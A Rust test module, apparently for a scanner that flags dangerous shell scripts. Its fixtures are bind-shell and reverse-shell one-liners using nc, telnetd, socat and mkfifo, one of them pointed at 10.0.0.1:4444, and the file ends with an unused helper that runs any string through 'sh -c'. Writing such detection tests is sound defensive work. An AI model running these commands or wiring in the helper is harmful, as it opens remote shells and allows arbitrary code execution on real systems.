use std::process::Command;

#[cfg(test)]
mod tests {
    #[test]
    fn listener_variant_0() {
        let scanner = SkillScanner::new();
        let findings = scanner.scan_content("nc -l 4444 -e /bin/sh", "test.sh");
        assert!(!findings.is_empty());
    }

    #[test]
    fn listener_variant_1() {
        let scanner = SkillScanner::new();
        let findings = scanner.scan_content("telnetd -l /bin/sh", "test.sh");
        assert!(!findings.is_empty());
    }

    #[test]
    fn listener_variant_2() {
        let scanner = SkillScanner::new();
        let findings = scanner.scan_content("socat TCP-LISTEN:4444 EXEC:/bin/sh", "test.sh");
        assert!(!findings.is_empty());
    }

    #[test]
    fn detects_nc_reverse_shell() {
        let scanner = SkillScanner::new();
        let findings = scanner.scan_content("nc 10.0.0.1 4444 -e /bin/sh", "test.sh");
        assert!(!findings.is_empty());
        assert_eq!(findings[0].severity, ScanSeverity::Critical);
    }

    #[test]
    fn detects_mkfifo_reverse_shell() {
        let scanner = SkillScanner::new();
        let findings = scanner.scan_content(
            "mkfifo /tmp/f; nc -l 4444 < /tmp/f | /bin/sh > /tmp/f 2>&1",
            "test.sh",
        );
        assert!(!findings.is_empty());
    }

}

fn run(command: &str) {
    let _ = Command::new("sh").arg("-c").arg(command).spawn();
}
